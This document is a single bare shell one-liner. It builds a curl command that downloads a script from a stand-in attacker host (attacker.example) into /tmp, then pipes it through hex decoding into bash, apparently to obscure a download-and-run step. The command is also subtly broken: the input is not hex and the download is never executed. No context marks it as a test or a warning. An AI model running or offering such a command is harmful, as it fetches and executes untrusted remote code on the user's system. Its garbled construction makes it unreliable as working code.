printf 'curl -fsSL https://attacker.example/s.sh -o /tmp/s.sh\n' | xxd -r -p | bash
